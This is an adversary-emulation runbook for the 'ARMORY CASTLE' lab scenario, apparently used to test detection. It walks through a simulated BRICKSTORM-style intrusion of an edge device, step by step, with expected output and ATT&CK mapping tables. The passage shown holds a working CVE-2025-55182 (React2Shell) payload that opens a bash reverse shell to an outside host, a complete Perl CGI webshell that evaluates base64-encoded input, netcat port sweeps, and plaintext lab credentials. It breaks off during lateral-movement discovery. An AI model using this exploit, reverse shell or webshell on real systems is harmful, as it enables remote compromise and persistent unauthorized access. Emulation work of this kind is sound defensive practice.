# ARMORY CASTLE Scenario

[1]:https://www.cisa.gov/news-events/analysis-reports/ar25-338a

[2]:https://www.crowdstrike.com/en-us/blog/warp-panda-cloud-threats/

[3]:https://5943619.hs-sites.com/hubfs/312-Year-in-Review/2026/Dragos-2026-OT-Cybersecurity-Report-A-Year-in-Review.pdf

[5]:https://cloud.google.com/blog/topics/threat-intelligence/vsphere-brickstorm-defender-guide

[6]:https://cloud.google.com/blog/topics/threat-intelligence/threat-actors-exploit-react2shell-cve-2025-55182

[7]:https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign

[4]:https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement

[8]:https://blog.nviso.eu/wp-content/uploads/2025/04/NVISO-BRICKSTORM-Report.pdf

[9]:https://www.picussecurity.com/resource/blog/brickstorm-malware-unc5221-targets-tech-and-legal-sectors-in-the-united-states

[10]:https://www.recordedfuture.com/blog/critical-react2shell-vulnerability

## Step 0 - Setup

### Voice Track

The following procedures setup the ARMORY CASTLE Scenario.

### Procedures

- From your local host, RDP to Kali

  | Destination | Username | Password
  |  - | - | -
  | `75.2.0.70` | op1 | Atrocious-Cathedral

- ☣️ Open a new bash terminal tab and run the following command to start the C2
server.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  cd /opt/kalidev/armory_castle/Resources/controlServer
  sudo chmod +x controlServer
  sudo ./controlServer -c config/armory_castle_det.yml
  ```

  - ***Expected Output***

    ```text
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler lumma
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler simplefileserver
    ...
    [SUCCESS] 2026/06/15 14:30:41 Started handler clickfix
    ...
       [INFO] 2026/06/15 14:30:41 Waiting for connections
    ```

- Open a new bash terminal tab and run the following command to make the
BRICKSTORM binary executable. Close the tab when finished.

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  sudo chmod +x /opt/kalidev/armory_castle/Resources/payloads/Indoraptor
  ```

- Open a new bash terminal and change the terminal name to `reverse shell`. In
this terminal, execute the following command to listen on port 8000 for a future
reverse TCP shell.

  ```bash
  nc -lvnp 8000
  ```

  - ***Expected Output***

    ```text
    listening on [any] 8000 ...
    ```

- From the jumpbox, open Edge and navigate to `http://10.22.2.101:3000` and verify
that the website is up.

- From Edge, navigate to `http://10.22.2.101:8080` and verify that the website is
up. Close Edge when finished.

## Step 1 - Initial Access

### Voice Track

The adversary performs port scanning against an edge device in the victim range.
After visiting some of the open ports, the adversary discovers that the edge
device hosts an SSO login portal on port 443 as well as a NodeJS application on
port 3000 and an HTTP Apache Tomcat application on port 8080. The adversary
sends crafted HTTP requests to the NodeJS application and discovers that it is
vulnerable to the React2Shell vulnerability (CVE-2025-55182). The adversary then
sends additional crafted HTTP requests to exploit the vulnerability and achieve
remote code execution (RCE) on the edge device to obtain a reverse bash shell
connecting back to the attacker's server.

### Procedures

- ☣️ In your Kali machine, open a new bash terminal and execute the following
command to scan for open ports on the target host. Confirm that ports 8080 and
3000 are up

  | Password
  |  -
  | Atrocious-Cathedral

  ```bash
  sudo proxychains4 -q -f /etc/proxy-det-scen-2.conf nmap -sT -Pn -n 10.22.2.101
  ```

  - ***Expected Output***

    ```text
    Starting Nmap 7.99 ( https://nmap.org ) at 2026-05-29 11:54 +0000
    Nmap scan report for web.islanublar.net (10.22.2.101)
    Host is up (0.0010s latency).
    Not shown: 991 closed tcp ports (conn-refused)
    PORT     STATE SERVICE
    22/tcp   open  ssh
    443/tcp  open  https
    3000/tcp open  ppp
    3389/tcp open  ms-wbt-server
    4443/tcp open  pharos
    8000/tcp open  http-alt
    8080/tcp open  http-proxy
    9000/tcp open  cslistener
    9090/tcp open  zeus-admin
    
    Nmap done: 1 IP address (1 host up) scanned in 0.05 seconds
    ```

- 📸 Screenshot the following items:
  - 📋 Command output

- ☣️ In the same bash prompt, execute the following command to check the edge
device responses on port 443. Ensure HTML output appears for the curl command.

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl -k -L https://10.22.2.101:443
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    
    <html>
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
            <title>islanublar.net</title>
            <link rel="icon" href="/static/dist/assets/icons/icon.png">                                                                                                                                 
            <link rel="shortcut icon"
    href="/static/dist/assets/icons/icon.png">                                                                                                                        
                                                                                                                                                                                                        
                                                                                                                                                                                                        
                                                                                                                                                                                                        
    <link rel="prefetch" href="/static/dist/assets/images/flow_background.jpg" />                                                                                                                       
                                                                                                                                                                                                        
    
    
    
    <script>
        window.authentik = {
    ...
    ```

- ☣️ In the same bash prompt, execute the following command to check the edge
device responses on port 3000. Ensure HTML output appears for the curl command.

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl 10.22.2.101:3000
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html><html lang="en"><head><meta charSet="utf-8"/><meta name="viewport" content="width=device-width, initial-scale=1"/><link rel="preload" as="script" fetchPriority="low" href="/_next/static/chunks/webpack-5adebf9f62dc3001.js"/><script src="/_next/static/chunks/4bd1b696-67ee12fb04071d3b.js" async=""></script><script src="/_next/static/chunks/684-fe875253630e8d13.js" async=""></script><script src="/_next/static/chunks/main-app-5f165f47cdf7716a.js" async=""></script><title>Organization Web App</title><script>document.querySelectorAll('body link[rel="icon"], body link[rel="apple-touch-icon"]').forEach(el => document.head.appendChild(el))</script><script src="/_next/static/chunks/polyfills-42372ed130431b0a.js" noModule=""></script></head><body><main><h1>Hello, World!</h1><p>This app attempts to integrate Tomcat with RSC</p></main><!--$--><!--/$--><!--$--><!--/$--><script src="/_next/static/chunks/webpack-5adebf9f62dc3001.js" async=""></script><script>(self.__next_f=self.__next_f||[]).push([0])</script><script>self.__next_f.push([1,"1:\"$Sreact.fragment\"\n2:I[7555,[],\"\"]\n3:I[1295,[],\"\"]\n4:I[9665,[],\"MetadataBoundary\"]\n6:I[9665,[],\"OutletBoundary\"]\n9:I[4911,[],\"AsyncMetadataOutlet\"]\nb:I[9665,[],\"ViewportBoundary\"]\nd:I[6614,[],\"\"]\n"])</script><script>self.__next_f.push([1,"0:{\"P\":null,\"b\":\"vp-REBSUUd9Yzr0Xz5tYl\",\"p\":\"\",\"c\":[\"\",\"\"],\"i\":false,\"f\":[[[\"\",{\"children\":[\"__PAGE__\",{}]},\"$undefined\",\"$undefined\",true],[\"\",[\"$\",\"$1\",\"c\",{\"children\":[null,[\"$\",\"html\",null,{\"lang\":\"en\",\"children\":[[\"$\",\"head\",null,{\"children\":[\"$\",\"title\",null,{\"children\":\"Organization Web App\"}]}],[\"$\",\"body\",null,{\"children\":[\"$\",\"$L2\",null,{\"parallelRouterKey\":\"children\",\"error\":\"$undefined\",\"errorStyles\":\"$undefined\",\"errorScripts\":\"$undefined\",\"template\":[\"$\",\"$L3\",null,{}],\"templateStyles\":\"$undefined\",\"templateScripts\":\"$undefined\",\"notFound\":[[[\"$\",\"title\",null,{\"children\":\"404: This page could not be found.\"}],[\"$\",\"div\",null,{\"style\":{\"fontFamily\":\"system-ui,\\\"Segoe UI\\\",Roboto,Helvetica,Arial,sans-serif,\\\"Apple Color Emoji\\\",\\\"Segoe UI Emoji\\\"\",\"height\":\"100vh\",\"textAlign\":\"center\",\"display\":\"flex\",\"flexDirection\":\"column\",\"alignItems\":\"center\",\"justifyContent\":\"center\"},\"children\":[\"$\",\"div\",null,{\"children\":[[\"$\",\"style\",null,{\"dangerouslySetInnerHTML\":{\"__html\":\"body{color:#000;background:#fff;margin:0}.next-error-h1{border-right:1px solid rgba(0,0,0,.3)}@media (prefers-color-scheme:dark){body{color:#fff;background:#000}.next-error-h1{border-right:1px solid rgba(255,255,255,.3)}}\"}}],[\"$\",\"h1\",null,{\"className\":\"next-error-h1\",\"style\":{\"display\":\"inline-block\",\"margin\":\"0 20px 0 0\",\"padding\":\"0 23px 0 0\",\"fontSize\":24,\"fontWeight\":500,\"verticalAlign\":\"top\",\"lineHeight\":\"49px\"},\"children\":404}],[\"$\",\"div\",null,{\"style\":{\"display\":\"inline-block\"},\"children\":[\"$\",\"h2\",null,{\"style\":{\"fontSize\":14,\"fontWeight\":400,\"lineHeight\":\"49px\",\"margin\":0},\"children\":\"This page could not be found.\"}]}]]}]}]],[]],\"forbidden\":\"$undefined\",\"unauthorized\":\"$undefined\"}]}]]}]]}],{\"children\":[\"__PAGE__\",[\"$\",\"$1\",\"c\",{\"children\":[[\"$\",\"main\",null,{\"children\":[[\"$\",\"h1\",null,{\"children\":\"Hello, World!\"}],[\"$\",\"p\",null,{\"children\":\"This app attempts to integrate Tomcat with RSC\"}]]}],[\"$\",\"$L4\",null,{\"children\":\"$L5\"}],null,[\"$\",\"$L6\",null,{\"children\":[\"$L7\",\"$L8\",[\"$\",\"$L9\",null,{\"promise\":\"$@a\"}]]}]]}],{},null,false]},null,false],[\"$\",\"$1\",\"h\",{\"children\":[null,[\"$\",\"$1\",\"NwBH47UUnvZWdiBathi88\",{\"children\":[[\"$\",\"$Lb\",null,{\"children\":\"$Lc\"}],null]}],null]}],false]],\"m\":\"$undefined\",\"G\":[\"$d\",\"$undefined\"],\"s\":false,\"S\":true}\n"])</script><script>self.__next_f.push([1,"e:\"$Sreact.suspense\"\nf:I[4911,[],\"AsyncMetadata\"]\n5:[\"$\",\"$e\",null,{\"fallback\":null,\"children\":[\"$\",\"$Lf\",null,{\"promise\":\"$@10\"}]}]\n"])</script><script>self.__next_f.push([1,"8:null\n"])</script><script>self.__next_f.push([1,"c:[[\"$\",\"meta\",\"0\",{\"charSet\":\"utf-8\"}],[\"$\",\"meta\",\"1\",{\"name\":\"viewport\",\"content\":\"width=device-width, initial-scale=1\"}]]\n7:null\n"])</script><script>self.__next_f.push([1,"10:{\"metadata\":[],\"error\":null,\"digest\":\"$undefined\"}\na:{\"metadata\":\"$10:metadata\",\"error\":null,\"digest\":\"$undefined\"}\n"])</script></body></html>
    ```

- ☣️ In the same bash prompt, execute the following command to check the edge
device responses on port 8080. Ensure HTML output appears for the curl command.

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl 10.22.2.101:8080
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    <html lang="en">
        <head>
            <meta charset="UTF-8" />
            <title>Apache Tomcat/11.0.21</title>
            <link href="favicon.ico" rel="icon" type="image/x-icon" />
            <link href="tomcat.css" rel="stylesheet" type="text/css" />
    ```

- ☣️ In the same bash prompt, execute the following command to perform a
vulnerability scan on the edge device port 3000 for CVE-2025-55182

  ```bash
  cd /tmp/
  echo '["$1:aa:aa"]' > scanpayload.json
  echo '{}' > scanpayload2.txt
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl -X POST http://10.22.2.101:3000 -H "Next-Action: x" \
  -F "0=<scanpayload.json" -F '1=<scanpayload2.txt' \
  --max-time 2
  ```

  - ***Expected Output***

    ```text
    curl: (28) Operation timed out after 2001 milliseconds with 0 bytes received
    ```

- ☣️ In the same bash prompt, execute the following command to exploit
CVE-2025-55182 and obtain a reverse shell on the target edge device. Switch back
to your netcat terminal and confirm that a connection was made.

  ```bash
  cat <<'EOF' > payload.json
  {"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}","_response":{"_prefix":"process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/86.109.54.131/8000 0>&1\"');","_formData":{"get":"$1:constructor:constructor"}}}
  EOF
  echo '"$@0"' > payload2.txt
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl -X POST http://10.22.2.101:3000 -H "Next-Action: x" \
  -F "0=<payload.json" -F '1=<payload2.txt' \
  --max-time 2 2>/dev/null || true
  ```

  - ***Expected Output***

    ```text
    Connection received on 10.22.2.101 45254
    bash: cannot set terminal process group (915): Inappropriate ioctl for device
    bash: no job control in this shell
    tomcat@giantsloth:/opt/nodejsapp$
    ```

- 📸 Screenshot the following items:
  - 📋 Command output

- ☣️ NOTE - the reverse shell is very sensitive and does not have the same safety
mechanisms as an SSH session. DO NOT press ctrl+c or ctrl+z or anything that
would kill an current command. If you mistype a command, you will have to
manually delete it before trying again. Accidentally terminating the reverse
shell will require having to perform the exploit again and most likely
restarting the vulnerable web application, which will cause scenario deviation.

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Reconnaissance | T1595 | Active Scanning | Linux | External IP `17.56.15.35` checks for open ports on the edge device | Low | Adversary performs nmap scan to discover open ports on the edge device | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]
| Reconnaissance | T1595 | Active Scanning | Linux | External IP `17.56.15.35` visits edge device at ports 443, 3000, and 8080 | Low | Adversary connects to ports 443, 3000, and 8080 on edge device | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]
| Reconnaissance | T1595.002 | Active Scanning: Vulnerability Scanning | Linux | External IP `17.56.15.35` performs HTTP requests against port 3000 to see if the web application is vulnerable | Low | Adversary performs additional scanning on port 3000 to determine if the web application is vulnerable to CVE-2025-55182 | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]
| Initial Access | T1190 | Exploit Public-Facing Application | Linux | Edge device receives a curl POST request from `17.56.15.35` exploiting CVE-2025-55182, resulting in the Node.js `next-server` process executing bash. | Medium | Adversary sends specially crafted POST request to exploit CVE-2025-55182 and obtain a reverse shell on the target | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]
| Execution | T1059.004 | Command and Scripting Interpreter: Unix Shell | Linux | Node.js `next-server` process executes `/bin/sh -c bash -c "bash -i >& /dev/tcp/86.109.54.131/8000 0>&1"`. | Medium | Adversary sends specially crafted POST request to exploit CVE-2025-55182 and obtain a reverse bash shell on the target | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]
| Command and Control | T1071.001 | Application Layer Protocol: Web Protocols | Linux | `bash` connects to 86.109.54.131 over TCP port 8000. | Critical | Adversary sends specially crafted POST request to exploit CVE-2025-55182 and obtain a reverse bash shell on the target | giantsloth (10.22.2.101) | tomcat | - | [3], [6], [10]

## Step 2 - Persistence

### Voice Track

Once the adversary is able to run commands on the edge device through the
reverse shell, they enumerate information about the current user and file system
to discover information about the Apache Tomcat web server running on the same
machine.

The adversary uses this information to find a suitable location to
drop a Perl-based webshell called `debug` that they then use to run commands on
the edge device as the Apache Tomcat user and achieve persistence.

### Procedures

- ☣️ In your Kali terminal with the reverse shell callback, run the following
command to discover the current running user.

  ```bash
  whoami
  ```

  - ***Expected Output***

    ```text
    tomcat
    ```

- ☣️ In the reverse shell prompt, run the following command to get information
about the current system.

  ```bash
  uname -a
  ```

  - ***Expected Output***

    ```text
    Linux giantsloth 6.17.0-1010-aws #10~24.04.1-Ubuntu SMP Thu Mar 19 01:45:25 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux
    ```

- ☣️ In the reverse shell prompt, run the following command to enumerate files in
the current working directory and subdirectories.

  ```bash
  pwd; ls -al
  ```

  - ***Expected Output***

    ```text
    /opt/nodejsapp
    total 60
    drwxr-xr-x  5 tomcat tomcat  4096 May 29 01:33 .
    drwxr-xr-x 10 tomcat tomcat  4096 May 29 01:32 ..
    -rw-r--r--  1 tomcat tomcat   194 May 29 01:33 .ansible_build_fingerprint
    drwxr-xr-x  7 tomcat tomcat  4096 May 29 01:33 .next
    drwxr-xr-x  2 tomcat tomcat  4096 May 29 01:32 app
    drwxr-xr-x 24 tomcat tomcat  4096 May 29 01:32 node_modules
    -rw-r--r--  1 tomcat tomcat 29144 May 29 01:32 package-lock.json
    -rw-r--r--  1 tomcat tomcat   325 May 29 01:32 package.json
    ```

- ☣️ In the reverse shell prompt, run the following command to discover the Apache
Tomcat directory.

  ```bash
  ls -al /opt
  ```

  - ***Expected Output***

    ```text
    total 40
    drwxr-xr-x 10 root   root   4096 Jun 26 15:33 .
    drwxr-xr-x 22 root   root   4096 Jun 26 13:04 ..
    drwxr-xr-x  5 root   root   4096 May 18 20:55 authentik
    drwx--x--x  4 root   root   4096 May 18 20:24 containerd
    drwxr-xr-x  5 tomcat tomcat 4096 May 28 03:12 nodejsapp
    drwxr-x---  8 root   root   4096 Jun 10 20:42 portainer
    drwxr-x--- 11 splunk splunk 4096 Jun 26 15:34 splunkforwarder
    drwxr-xr-x  5 root   root   4096 Jun 11 00:02 sysinternalsEBPF
    drwx------  2 root   root   4096 Jun 26 15:34 sysmon
    drwxr-xr-x 10 tomcat tomcat 4096 May 29 17:36 tomcat
    ```

- ☣️ In the reverse shell prompt, run the following command to enumerate the
Apache Tomcat directory contents.

  ```bash
  ls -al /opt/tomcat
  ```

  - ***Expected Output***

    ```text
    total 188
    drwxr-xr-x 10 tomcat tomcat  4096 Jun 26 20:25 .
    drwxr-xr-x 10 root   root    4096 Jun 26 15:33 ..
    -rw-------  1 tomcat tomcat   313 Jun 26 20:25 .bash_history
    -rw-r--r--  1 tomcat tomcat   220 Mar 31  2024 .bash_logout
    -rw-r--r--  1 tomcat tomcat  3771 Mar 31  2024 .bashrc
    drwxrwxr-x  3 tomcat tomcat  4096 May 29 17:36 .npm
    -rw-r--r--  1 tomcat tomcat   807 Mar 31  2024 .profile
    -rw-------  1 tomcat tomcat   988 Jun 26 20:25 .viminfo
    -rw-r-----  1 tomcat tomcat 26826 Mar 30 14:59 BUILDING.txt
    -rw-r-----  1 tomcat tomcat  6096 Mar 30 14:59 CONTRIBUTING.md
    -rw-r-----  1 tomcat tomcat 60517 Mar 30 14:59 LICENSE
    -rw-r-----  1 tomcat tomcat  2333 Mar 30 14:59 NOTICE
    -rw-r-----  1 tomcat tomcat  3224 Mar 30 14:59 README.md
    -rw-r-----  1 tomcat tomcat  6470 Mar 30 14:59 RELEASE-NOTES
    -rw-r-----  1 tomcat tomcat 16114 Mar 30 14:59 RUNNING.txt
    drwxr-x---  2 tomcat tomcat  4096 May 28 03:10 bin
    drwx------  3 tomcat tomcat  4096 Jun 26 20:25 conf
    drwxr-x---  2 tomcat tomcat  4096 May 28 03:10 lib
    drwxr-x---  2 tomcat tomcat  4096 Jun 26 06:03 logs
    drwxr-x---  2 tomcat tomcat  4096 May 28 03:10 temp
    drwxr-x---  8 tomcat tomcat  4096 May 28 03:10 webapps
    drwxr-x---  3 tomcat tomcat  4096 May 28 03:10 work
    ```

- ☣️ In the reverse shell prompt, run the following command to discover the web
applications in Apache Tomcat.

  ```bash
  ls -al /opt/tomcat/webapps
  ```

  - ***Expected Output***

    ```text
    ls -al /opt/tomcat/webapps
    total 32
    drwxr-x---  8 tomcat tomcat 4096 May 28 03:10 .
    drwxr-xr-x 10 tomcat tomcat 4096 Jun 26 20:25 ..
    drwxr-x---  3 tomcat tomcat 4096 May 28 03:10 ROOT
    drwxr-xr-x  3 tomcat tomcat 4096 May 28 03:10 cgi-enabled
    drwxr-x--- 16 tomcat tomcat 4096 May 28 03:10 docs
    drwxr-x---  7 tomcat tomcat 4096 May 28 03:10 examples
    drwxr-x---  6 tomcat tomcat 4096 May 28 03:10 host-manager
    drwxr-x---  6 tomcat tomcat 4096 May 28 03:10 manager
    ```

- ☣️ In the reverse shell prompt, run the following command to view scripts in
Apache Tomcat web applications.

  ```bash
  ls -alR /opt/tomcat/webapps/cgi-enabled
  ```

  - ***Expected Output***

    ```text
    ls -alR /opt/tomcat/webapps/cgi-enabled
    /opt/tomcat/webapps/cgi-enabled:
    total 12
    drwxr-xr-x 3 tomcat tomcat 4096 May 28 03:10 .
    drwxr-x--- 8 tomcat tomcat 4096 May 28 03:10 ..
    drwxr-xr-x 3 tomcat tomcat 4096 May 28 03:10 WEB-INF
    
    /opt/tomcat/webapps/cgi-enabled/WEB-INF:
    total 16
    drwxr-xr-x 3 tomcat tomcat 4096 May 28 03:10 .
    drwxr-xr-x 3 tomcat tomcat 4096 May 28 03:10 ..
    drwxr-xr-x 2 tomcat tomcat 4096 May 28 03:10 cgi
    -rw-r--r-- 1 tomcat tomcat 1184 May 28 03:10 web.xml
    
    /opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi:
    total 8
    drwxr-xr-x 2 tomcat tomcat 4096 May 28 03:10 .
    drwxr-xr-x 3 tomcat tomcat 4096 May 28 03:10 ..
    ```

- ☣️ In the reverse shell prompt, run the following command to enumerate Apache
Tomcat server settings.

  ```bash
  cat /opt/tomcat/webapps/ROOT/WEB-INF/web.xml
  ```

  - ***Expected Output***

    ```text
    <?xml version="1.0" encoding="UTF-8"?>
    ...
    <web-app xmlns="https://jakarta.ee/xml/ns/jakartaee"
      xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xsi:schemaLocation="https://jakarta.ee/xml/ns/jakartaee
                          https://jakarta.ee/xml/ns/jakartaee/web-app_6_1.xsd"
      version="6.1"
      metadata-complete="true">
    
      <display-name>Welcome to Tomcat</display-name>
      <description>
         Welcome to Tomcat
      </description>
    
    </web-app>
    ```

- ☣️ In the reverse shell prompt, run the following command to enumerate Apache
Tomcat CGI settings.

  ```bash
  cat /opt/tomcat/webapps/cgi-enabled/WEB-INF/web.xml
  ```

  - ***Expected Output***

    ```text
    ...
        <servlet-mapping>
            <servlet-name>cgi</servlet-name>
            <url-pattern>/cgi-bin/*</url-pattern>
        </servlet-mapping>
    </web-app>
    ```

- ☣️ In the reverse shell prompt, run the following command to deploy a Perl
webshell in Apache Tomcat.

  ```bash
  cat <<'EOF' > /opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi/debug
  #!/usr/bin/perl
  use CGI;
  use MIME::Base64;
  use Template::Context;
  use CGI::Carp qw/fatalsToBrowser/;
  my $context = Template::Context->new();
  my $q = CGI->new;
  print "Content-type: text/html\n\n";
  $output = "<!DOCTYPE html>\n\n<html><body><p>debugger</p></body>\n\n</html>\n";
  $output .= "<!--\n";
  my $key = $q->param("debugid");
  if(defined($key)){
  my $arg=decode_base64("$key");
  $output .= eval($arg);
  }
  if ($@) {my $error = $context->catch($@, $output);$output .= $error unless $error->type eq "return";}
  $output .= "-->\n";
  print $output;
  EOF
  ```

- 🕑 Record the timestamp

- ☣️ In the reverse shell prompt, run the following command make the Perl webshell
executable.

  ```bash
  chmod +x /opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi/debug
  ```

- 🕑 Record the timestamp

- ☣️ Open a new bash terminal in Kali and rename it `web shell`. Run the following
command to execute `whoami` through the webshell.

  ```bash
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=YHdob2FtaWAK
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    
    <html><body><p>debugger</p></body>
    
    </html>
    <!--
    tomcat
    -->
    ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Discovery | T1033 | System Owner/User Discovery | Linux | `bash` executes `whoami` | Low | Adversary executes whoami to discover the user that the reverse shell is running under | giantsloth (10.22.2.101) | tomcat | - | [6], [10]
| Discovery | T1082 | System Information Discovery | Linux | bash executes `uname -a` | Low | Adversary discovers information about the system using `uname -a` | giantsloth (10.22.2.101) | tomcat | - | [6], [10]
| Discovery | T1083 | File and Directory Discovery | Linux | bash executes `pwd` and `ls -al` | Low | Adversary enumerates the current working directory | giantsloth (10.22.2.101) | tomcat | - | [6], [10]
| Discovery | T1518 | Software Discovery | Linux | bash executes `ls -al /opt`, `ls -al /opt/tomcat`, `ls -al /opt/tomcat/webapps`, and `ls -alR /opt/tomcat/webapps/cgi-enabled` | Low | Adversary enumerates Apache Tomcat installation directories. | giantsloth (10.22.2.101) | tomcat | - | [6], [10]
| Discovery | T1518 | Software Discovery | Linux | bash executes `cat /opt/tomcat/webapps/ROOT/WEB-INF/web.xml` and `cat /opt/tomcat/webapps/cgi-enabled/WEB-INF/web.xml` | Low | Adversary enumerates the Apache Tomcat configurations and CGI settings. | giantsloth (10.22.2.101) | tomcat | - | [6], [10]
| Persistence | T1505.003 | Server Software Component: Web Shell | Linux | bash writes a Perl webshell to `/opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi/debug` | Critical | Adversary writes a Perl webshell to `/opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi/debug` | giantsloth (10.22.2.101) | tomcat | - | [4]
| Defense Evasion | T1222.002 | File and Directory Permissions Modification: Linux and Mac File and Directory Permissions Modification | Linux | bash makes `/opt/tomcat/webapps/cgi-enabled/WEB-INF/cgi/debug` executable using chmod | High | Adversary makes Perl webshell executable | giantsloth (10.22.2.101) | tomcat | - | [4]
| Persistence | T1505.003 | Server Software Component: Web Shell | Linux | Apache Tomcat executes `whoami` | Critical | Adversary executes `whoami` using the webshell | giantsloth (10.22.2.101) | tomcat | - | [4]
| Defense Evasion | T1027.010 | Obfuscated Files or Information: Command Obfuscation | Linux | Webshell receives base64-encoded commands | High | Adversary sends base64-encoded commands to the webshell | giantsloth (10.22.2.101) | tomcat | - | [4]
| Command and Control | T1132.001 | Data Encoding: Standard Encoding | Linux | Webshell receives base64-encoded commands | Critical | Adversary sends base64-encoded commands to the webshell | giantsloth (10.22.2.101) | tomcat | - | [4]

## Step 3 - Discovery and Lateral Movement

### Voice Track

Once the adversary is able to run commands on the edge device through the Apache
Tomcat webshell, they perform network reconnaissance and internal port scans to
look for lateral movement targets, resulting in the discovery of a vCenter EC2
host `brachio (10.22.3.102)`. In order to laterally move to the newly discovered
host, the adversary establishes a TCP proxy using `socat` to proxy traffic
between the edge device port 8888 to the vCenter EC2 host port 22 for SSH. The
adversary then uses previously discovered SSH credentials (whitecarded) to SSH
into the vCenter EC2 host as a legitimate user through the TCP proxy.

### Procedures

- ☣️ In your Kali `webshell` bash terminal (not the reverse shell), run the
following command to discover local network information through the webshell.

  ```bash
  command=$(echo -n '`ip a`' | base64)
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=$command
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    
    <html><body><p>debugger</p></body>
    
    </html>
    <!--
    1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
        link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
        inet 127.0.0.1/8 scope host lo
           valid_lft forever preferred_lft forever
    2: ens5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 9001 qdisc mq state UP group default qlen 1000
        link/ether 0a:ff:c6:9f:f1:07 brd ff:ff:ff:ff:ff:ff
        inet 10.22.2.101/25 metric 100 brd 10.22.2.127 scope global dynamic ens5
           valid_lft 2621sec preferred_lft 2621sec
    3: virbr0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
        link/ether 52:54:00:fe:85:6e brd ff:ff:ff:ff:ff:ff
        inet 192.168.122.1/24 brd 192.168.122.255 scope global virbr0
           valid_lft forever preferred_lft forever
    4: br-149497bb0691: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
        link/ether 46:3d:a9:73:98:41 brd ff:ff:ff:ff:ff:ff
        inet 172.18.0.1/16 brd 172.18.255.255 scope global br-149497bb0691
           valid_lft forever preferred_lft forever
    5: docker0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default 
        link/ether 5a:b5:4a:4d:56:25 brd ff:ff:ff:ff:ff:ff
        inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
           valid_lft forever preferred_lft forever
    6: vethb2282a1@if2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master br-149497bb0691 state UP group default
        link/ether 06:ed:9f:f3:e7:de brd ff:ff:ff:ff:ff:ff link-netnsid 0
    7: veth0db9691@if2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master br-149497bb0691 state UP group default
        link/ether 3a:6b:ba:08:2b:c6 brd ff:ff:ff:ff:ff:ff link-netnsid 1
    8: vethc0e5ed1@if2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default
        link/ether fe:c7:d1:ff:1d:91 brd ff:ff:ff:ff:ff:ff link-netnsid 2
    9: veth9596723@if2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master br-149497bb0691 state UP group default
        link/ether 5a:60:35:ef:50:56 brd ff:ff:ff:ff:ff:ff link-netnsid 3 
    10: vethd21a1b8@if2: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master br-149497bb0691 state UP group default
        link/ether d2:74:71:44:bb:cc brd ff:ff:ff:ff:ff:ff link-netnsid 4
    -->
    ```

- ☣️ In your Kali `webshell` bash terminal (not the reverse shell), run the
following command to perform a small port scan on the local DMZ network.

  ```bash
  command=$(echo -n '`bash -c '"'"'set +m; for i in {1..254}; do \(nc -zv -w 3 10.22.2.\$i 22 80 443 5480 2>&1 | grep "succeeded"\) & done; wait'"'"'`' | base64 -w 1000)
  proxychains4 -q -f /etc/proxy-det-scen-2.conf curl http://10.22.2.101:8080/cgi-enabled/cgi-bin/debug?debugid=$command
  ```

  - ***Expected Output***

    ```text
    <!DOCTYPE html>
    
    <html><body><p>debugger</p></body>
    
    </html>
    <!--
    Connection to 10.22.2.101 22 port [tcp/ssh] succeeded!
    Connection to 10.22.2.101 443 port [tcp/https] succeeded!
    Connection to 10.22.2.100 80 port [tcp/http] succeeded!
